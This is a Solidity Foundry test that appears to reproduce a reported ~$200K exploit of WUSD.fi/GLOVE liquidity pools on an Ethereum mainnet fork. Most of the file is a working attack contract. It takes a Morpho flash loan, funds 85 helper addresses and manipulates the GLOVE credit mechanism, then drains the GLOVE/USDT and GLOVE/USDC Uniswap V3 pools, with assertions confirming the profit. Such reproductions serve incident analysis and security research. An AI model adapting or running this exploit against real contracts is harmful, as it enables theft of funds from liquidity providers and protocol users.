// SPDX-License-Identifier: MIT
pragma solidity ^0.8.13;

import {Test} from "forge-std/Test.sol";
import {IERC20} from "forge-std/interfaces/IERC20.sol";

interface IMorphoFlashLoan {
    function flashLoan(address token, uint256 assets, bytes calldata data) external;
}

interface IWUSD is IERC20 {
    function wrap(address fiatcoin, uint256 amount, address referrer) external;
    function unwrap(address fiatcoin, uint256 amount) external;
}

interface IGlove is IERC20 {
    function creditOf(address account) external view returns (uint256);
}

interface IUniswapV3Pool {
    function swap(
        address recipient,
        bool zeroForOne,
        int256 amountSpecified,
        uint160 sqrtPriceLimitX96,
        bytes calldata data
    ) external returns (int256 amount0, int256 amount1);
}

interface ICollector {
    function use(address receiver) external;
}

library WUSDGloveTokenOps {
    function safeApprove(IERC20 token, address spender, uint256 amount) internal {
        (bool ok, bytes memory ret) =
            address(token).call(abi.encodeWithSelector(IERC20.approve.selector, spender, amount));
        require(ok && (ret.length == 0 || abi.decode(ret, (bool))), "approve failed");
    }

    function safeTransfer(IERC20 token, address to, uint256 amount) internal {
        (bool ok, bytes memory ret) = address(token).call(abi.encodeWithSelector(IERC20.transfer.selector, to, amount));
        require(ok && (ret.length == 0 || abi.decode(ret, (bool))), "transfer failed");
    }
}

// @KeyInfo - Total Lost : ~$200K from WUSD.fi/GLOVE liquidity pools
// Attack Tx : https://etherscan.io/tx/0x2051c1f8d43730c41cc353b5dffd8cc59f96cb1ca56fdce4b28fb127bdb37712
// Attacker : https://etherscan.io/address/0x88329a09428778f62bc0c8baac0997864e5a57f8
// Vulnerable Contract : https://etherscan.io/address/0x068e3563b1c19590f822c0e13445c4fa1b9eefa5
contract WUSDGloveTest is Test {
    uint256 internal constant FORK_BLOCK = 25_170_425;
    uint256 internal constant TX_TIMESTAMP = 1_779_689_279;

    address internal constant ATTACKER = 0x88329A09428778F62BC0C8BAac0997864E5a57f8;
    address internal constant MORPHO = 0xBBBBBbbBBb9cC5e90e3b3Af64bdAF62C37EEFFCb;
    address internal constant COLLECTOR = 0x62f2819D505249e63B1DAf31B44f152247feb5d5;
    address internal constant UNISWAP_V3_ROUTER = 0xE592427A0AEce92De3Edee1F18E0157C05861564;
    address internal constant NONFUNGIBLE_POSITION_MANAGER = 0xC36442b4a4522E871399CD717aBDD847Ab11FE88;

    IERC20 internal constant USDT = IERC20(0xdAC17F958D2ee523a2206206994597C13D831ec7);
    IERC20 internal constant USDC = IERC20(0xA0b86991c6218b36c1d19D4a2e9Eb0cE3606eB48);
    IERC20 internal constant WUSD = IERC20(0x068E3563b1c19590F822c0e13445c4FA1b9EEFa5);
    IERC20 internal constant GLOVE = IERC20(0x70c5f366dB60A2a0C59C4C24754803Ee47Ed7284);

    address internal constant GLOVE_USDT_POOL = 0xa2Bd1A142ff49131B8CC70A332bdA0125018c324;
    address internal constant GLOVE_USDC_POOL = 0xB89F65D6c7d33A35Da7C01934e310a6f40E18A1f;

    uint256 internal constant EXPECTED_USDT_BALANCE = 66_511_428_763;
    uint256 internal constant EXPECTED_USDT_PROFIT = 8_080_161_526;
    uint256 internal constant EXPECTED_USDC_PROFIT = 11_578_446_056;
    uint256 internal constant MIN_USDT_PROFIT = 8_000e6;
    uint256 internal constant MIN_USDC_PROFIT = 10_000e6;

    WUSDGloveAttackImplementation internal implementation;

    function setUp() public {
        vm.createSelectFork("eth", FORK_BLOCK);
        vm.roll(FORK_BLOCK + 1);
        vm.warp(TX_TIMESTAMP);

        implementation = new WUSDGloveAttackImplementation();
        vm.etch(ATTACKER, abi.encodePacked(hex"ef0100", address(implementation)));

        vm.label(ATTACKER, "Attacker");
        vm.label(address(implementation), "Local attack implementation");
        vm.label(MORPHO, "Morpho");
        vm.label(COLLECTOR, "Collector");
        vm.label(UNISWAP_V3_ROUTER, "Uniswap V3 Router");
        vm.label(NONFUNGIBLE_POSITION_MANAGER, "Position Manager");
        vm.label(address(USDT), "USDT");
        vm.label(address(USDC), "USDC");
        vm.label(address(WUSD), "WUSD");
        vm.label(address(GLOVE), "GLOVE");
        vm.label(GLOVE_USDT_POOL, "GLOVE/USDT Pool");
        vm.label(GLOVE_USDC_POOL, "GLOVE/USDC Pool");
    }

    function testExploit() public {
        emit log_named_decimal_uint("[Begin] Attacker USDC", USDC.balanceOf(ATTACKER), 6);
        emit log_named_decimal_uint("[Begin] Attacker USDT", USDT.balanceOf(ATTACKER), 6);
        emit log_named_decimal_uint("[Begin] GLOVE/USDC Pool USDC", USDC.balanceOf(GLOVE_USDC_POOL), 6);
        emit log_named_decimal_uint("[Begin] GLOVE/USDT Pool USDT", USDT.balanceOf(GLOVE_USDT_POOL), 6);

        attack();

        emit log_named_decimal_uint("[End] Attacker USDC", USDC.balanceOf(ATTACKER), 6);
        emit log_named_decimal_uint("[End] Attacker USDT", USDT.balanceOf(ATTACKER), 6);
        emit log_named_decimal_uint("[End] GLOVE/USDC Pool USDC", USDC.balanceOf(GLOVE_USDC_POOL), 6);
        emit log_named_decimal_uint("[End] GLOVE/USDT Pool USDT", USDT.balanceOf(GLOVE_USDT_POOL), 6);
    }

    function attack() public {
        uint256 beforeAttackerUsdc = USDC.balanceOf(ATTACKER);
        uint256 beforeAttackerUsdt = USDT.balanceOf(ATTACKER);
        uint256 beforePoolUsdc = USDC.balanceOf(GLOVE_USDC_POOL);
        uint256 beforePoolUsdt = USDT.balanceOf(GLOVE_USDT_POOL);

        vm.prank(ATTACKER, ATTACKER);
        WUSDGloveAttackImplementation(ATTACKER).attack();

        uint256 usdtProfit = USDT.balanceOf(ATTACKER) - beforeAttackerUsdt;
        uint256 usdcProfit = USDC.balanceOf(ATTACKER) - beforeAttackerUsdc;

        assertEq(USDT.balanceOf(ATTACKER), EXPECTED_USDT_BALANCE, "USDT balance drift");
        assertEq(usdtProfit, EXPECTED_USDT_PROFIT, "USDT profit drift");
        assertEq(usdcProfit, EXPECTED_USDC_PROFIT, "USDC profit drift");
        assertGt(usdtProfit, MIN_USDT_PROFIT, "USDT profit low");
        assertGt(usdcProfit, MIN_USDC_PROFIT, "USDC profit low");
        assertGt(beforePoolUsdc - USDC.balanceOf(GLOVE_USDC_POOL), MIN_USDC_PROFIT, "USDC drain low");
        assertGt(beforePoolUsdt - USDT.balanceOf(GLOVE_USDT_POOL), 0, "USDT pool not drained");
    }
}

contract WUSDGloveAttackImplementation {
    using WUSDGloveTokenOps for IERC20;

    IMorphoFlashLoan internal constant MORPHO = IMorphoFlashLoan(0xBBBBBbbBBb9cC5e90e3b3Af64bdAF62C37EEFFCb);
    IERC20 internal constant USDT = IERC20(0xdAC17F958D2ee523a2206206994597C13D831ec7);
    IERC20 internal constant USDC = IERC20(0xA0b86991c6218b36c1d19D4a2e9Eb0cE3606eB48);
    IWUSD internal constant WUSD = IWUSD(0x068E3563b1c19590F822c0e13445c4FA1b9EEFa5);
    IGlove internal constant GLOVE = IGlove(0x70c5f366dB60A2a0C59C4C24754803Ee47Ed7284);
    ICollector internal constant COLLECTOR = ICollector(0x62f2819D505249e63B1DAf31B44f152247feb5d5);
    IUniswapV3Pool internal constant GLOVE_USDT_POOL = IUniswapV3Pool(0xa2Bd1A142ff49131B8CC70A332bdA0125018c324);
    IUniswapV3Pool internal constant GLOVE_USDC_POOL = IUniswapV3Pool(0xB89F65D6c7d33A35Da7C01934e310a6f40E18A1f);

    uint256 internal constant FLASH_LOAN_AMOUNT = 81_845_577_299_893;
    uint256 internal constant WRAP_AMOUNT = 100_000e6;
    uint256 internal constant WRAP_FEE = 1_000e6;
    uint256 internal constant HELPER_COUNT = 0x55;
    uint256 internal constant BUY_GLOVE_USDT_IN = 2_154_605_472_298;
    uint256 internal constant CREDITIZE_UNWRAP_AMOUNT = 10_000;
    address internal constant EPOCH_HELPER = 0xF04F2E35E0EC5a2511503969Cf1676436020109a;

    function attack() external {
        MORPHO.flashLoan(
            address(USDT),
            FLASH_LOAN_AMOUNT,
            abi.encode(
                uint256(0x50),
                address(USDT),
                BUY_GLOVE_USDT_IN,
                CREDITIZE_UNWRAP_AMOUNT,
                HELPER_COUNT,
                address(USDT),
                address(USDC),
                uint256(1_020_508_658_418_770_893_113_176)
            )
        );
    }

    function onMorphoFlashLoan(uint256 assets, bytes calldata) external {
        require(msg.sender == address(MORPHO), "not Morpho");
        require(assets == FLASH_LOAN_AMOUNT, "assets drift");

        address[85] memory helpers = _helpers();
        for (uint256 i; i < HELPER_COUNT; ++i) {
            USDT.safeTransfer(helpers[i], WRAP_AMOUNT + WRAP_FEE);
            _callHelper(helpers[i], "");
        }

        USDT.safeTransfer(EPOCH_HELPER, (WRAP_AMOUNT + WRAP_FEE) * 100);
        _callHelper(EPOCH_HELPER, abi.encodePacked(HELPER_SELECTOR, bytes8(0)));

        for (uint256 i; i < HELPER_COUNT; ++i) {
            _callHelper(helpers[i], abi.encodePacked(HELPER_SELECTOR, bytes4(0)));
        }
        _callHelper(EPOCH_HELPER, abi.encode(uint256(100 * WRAP_AMOUNT * 1e12), uint256(100 * WRAP_AMOUNT)));

        GLOVE_USDT_POOL.swap(address(this), false, int256(BUY_GLOVE_USDT_IN), 1_461_446_703_485_210_103_287_273_052_203_988_822_378_723_970_341, "");
        COLLECTOR.use(address(0));
        WUSD.unwrap(address(USDT), CREDITIZE_UNWRAP_AMOUNT);

        uint256 gloveCredit = GLOVE.creditOf(address(this));
        GLOVE_USDT_POOL.swap(address(this), true, int256(gloveCredit), 1_020_508_658_418_770_893_113_176, "");

        gloveCredit = GLOVE.creditOf(address(this));
        GLOVE_USDC_POOL.swap(address(this), true, int256(gloveCredit), 1_020_508_658_418_770_893_113_176, "");

        USDT.safeApprove(address(MORPHO), assets);
    }

    function uniswapV3SwapCallback(int256 amount0Delta, int256 amount1Delta, bytes calldata) external {
        bool isUsdtPool = msg.sender == address(GLOVE_USDT_POOL);
        bool isUsdcPool = msg.sender == address(GLOVE_USDC_POOL);
        require(isUsdtPool || isUsdcPool, "bad pool");

        if (amount0Delta > 0) {
            IERC20(address(GLOVE)).safeTransfer(msg.sender, uint256(amount0Delta));
        }
        if (amount1Delta > 0) {
            (isUsdtPool ? USDT : USDC).safeTransfer(msg.sender, uint256(amount1Delta));
        }
    }

    bytes4 internal constant HELPER_SELECTOR = 0x4c5fab94;

    function _callHelper(address helper, bytes memory data) internal {
        (bool ok, bytes memory ret) = helper.call(data);
        require(ok, string(ret));
    }

    function _helpers() internal pure returns (address[85] memory helpers) {
        helpers = [
            address(0x87e93e0F5a882bD0abF3806595bED0b2bB3B77b0),
            address(0x0EFD131F04a98d26C9b51d600A4b34154572F636),
            address(0x04D3637336dF7221925303826C4498BAEADdbF66),
            address(0xDd178f5F6f12Ad828aA4A1ba8C818fDc4744172D),
            address(0xc126EA8EdA18361B7b178f8c3Ad6E35D77849bcF),
            address(0x5B23581cA2e14d26aD2E98FE38738Ce41d9b30B1),
            address(0xAE2Edfca6a5245b30EC3dcc8BAD81F6973a14A0C),
            address(0x99e8dcd0e29228fdFCc7141b6CE9692633cbd92C),
            address(0xDe98E10106208554275689998c3c4971fEE73E93),
            address(0x93c827835e39e71B5D868519BfA30005004D4766),
            address(0x445e81c72976BDb045838587E887334fc07f9A1F),
            address(0x69cD4C3F0840377263c44499B73c41b880Ab311A),
            address(0x060c0808A2a8B3eCc4ae7612b25e7551CD1c697d),
            address(0x19A691A45D626Bd5A2839eB41C7c32515794944a),
            address(0x247a694000dae1BdE26779D553e2f8C71A8800E6),
            address(0x3146165ea9A28Ee35397913Ff3B31d15d5189CDC),
            address(0x22985d55A6e0631b52A9818c635345a178F51823),
            address(0xC6596483B4a2b769df0EB94B3f3dca974540219b),
            address(0x7F44513a238d6adfdF70572059bCAb566Dbbe22D),
            address(0xE6f22de3212619Df773587fE9883C0d214EaBAC5),
            address(0x091AD68a677d66E8982c2509f3e9B51ab0B9019b),
            address(0xF8e3941cBdbA2281726c77C294f634d800f5074A),
            address(0x1A7366908ddeb09145f5dc2Ca39C047704732a41),
            address(0x0F082448aFa2839C4cC2c3438cD42a5ed6941658),
            address(0x1092d67De3ED10c4D7DDEDCc548B3548531DC44A),
            address(0x09679716258992bCF8a39e70230f448f8F782527),
            address(0xbd21d66077Fb5B5be9E482f7f55143B28538cE89),
            address(0x3c209f8196EeD3E2EcA51487118b805DDfbcd632),
            address(0x026Faad50c05ff6b80cd6B03B3160A54042b11A8),
            address(0xB16f9d0521e1C1CE97134657F3110C839a968357),
            address(0x1DD5197C4D00B0D2824275AE1492531DeFBe9764),
            address(0x3B125940e0FB0Ba7e460AE353aEB62f86D6315c5),
            address(0xd36aDa1ffDb3450DEbE328E50B6369c4b4c5C447),
            address(0x2bE585bA69abDa190CDdd99ecf11ae28497867D3),
            address(0x26dF6e274a0186969d04457E97C6a17642C8876B),
            address(0x9b43096f11d917AE4453305e59e7e71438eb6c0d),
            address(0x23c98E0f260075a6139C0173f795a935c72F5d8A),
            address(0x6f02e975324A11b7B6D10E6f16502C26f5C97E0a),
            address(0x67893e57BF605fC9200C3a1155565a94Ad315F9E),
            address(0x3171D0d32D00C19B20A1EbbeA9f2981ED35146cc),
            address(0x4C1be957C1EeEBA613c4B0391CA5E38193C45C2b),
            address(0xc44924D7C407882B847e68c84f56639a85E2B384),
            address(0x49B48625c2bA35fce4f874600C143020ae50530C),
            address(0x3DaF8517cEF92d2d4EA6F85AbBcC73b8a03Cab6B),
            address(0xcDf706bd5cC7A5023fc50142f3860556adbc68ee),
            address(0x48c09A4620eE61B58692248AEED1989cA439f173),
            address(0x023162aAe7A8ffAD83e28435EAc3249BCDe1470d),
            address(0x31485669fAfaB8Faa0E64382d47A74B14fF43388),
            address(0x3979Ef54Cf080bfe40806A401c01DE1079cefDC9),
            address(0x8934F4A7A2d98a309be84Ea9297d2d07c5932F80),
            address(0x7BbdcB0d12D1A87BA031F8A9Dc8692CEbd3c1384),
            address(0x02f0E243BBb053fE2e3890c0816f8E4D9426681D),
            address(0xE4c97f4b8abB6257766F0D619E6FFFed2967C3d9),
            address(0xd6241C1ff32e4a0c8e5750117595B6a168157d27),
            address(0x5E27C3A52DFFCEb8325a479dDae5F7CA7Ebf02C9),
            address(0xE32350788a77B7D76Fc9D4260a5aa798A8D2d0f7),
            address(0x067DE6Ab645c07579ed387Af1B73Ce9eff89941c),
            address(0x6C904e4a3aC46D6b43AB1c71EfB29c34128d5Ee0),
            address(0xbfaE10db4B7b42d7388A97De571D86eCAaf65984),
            address(0x94669fc7FFcA061aF9E300298BF94472cd5E1aBF),
            address(0xe8A62bFbc2F4aD9031Ef6e0329d2E4CccD12516C),
            address(0x823E7e49F7C1A6291131286901dEA79Ca0079ff1),
            address(0x9Bdbbd481F5267d07702bA37f721997BA9fF4400),
            address(0xC8C58428E4DD2513f6b7472Baa7DE58aF0615Ccd),
            address(0x5c535730AC84AF58EB997f7cf02CE8f9199CC22e),
            address(0x9A66C2a1F90Ef541ae71aa1025EBe2c7234a2657),
            address(0xF32D7aA41692DcccA3ed5B437041B593701fa040),
            address(0x5442Fb1Bd6e0bb60F6A4D1839CFc4fB1b5D5ECD7),
            address(0xdDB5038D8045F75402469f383eBEc1066B518ae1),
            address(0x20a4904c7940C9548539AE15c4b0671517332A4a),
            address(0x9707580C4d4F4F3A0850D4F9d3CBE2592804CCA1),
            address(0x8b963bBaf5A3ebb0D8e089930d6F3D0b13Cf852a),
            address(0xE9DC9423a41Ec51c41F799c4B3Cd15ad56f8170F),
            address(0xc2116C7B7df80dfC067554E68f44bFE14cB78ECa),
            address(0xF6D2a0405b1622B65326942e034ff4206AFeb7ef),
            address(0x2Cc70Dd5c75A57b05224776f84Adf5b892Ac3bd1),
            address(0xA40c7d589D5fb0CB3F9FdCB87CFc9fb8CC8EbBcB),
            address(0x30AC0798F74432C74578083CA925bafEfEEaaB75),
            address(0xd917d0FA190B41B0703F22d05c9805Cf48Ff118D),
            address(0xB37F75Fe1018FDF6d6ECBfc5ea976BaD39723056),
            address(0x50d8F6A35a9DC22a5a1213883C80fCC454766513),
            address(0x7A1d63CD0Edc182FD4d679581fc9125B6b8dE590),
            address(0xa201e2AaBb57063497d418289bbab0DDa525e2A6),
            address(0x6f8BC088f24383ceD4847bFf0358853a939a144b),
            address(0x3Dc280480bd54AA9C764705bF4494A3183651645)
        ];
    }
}
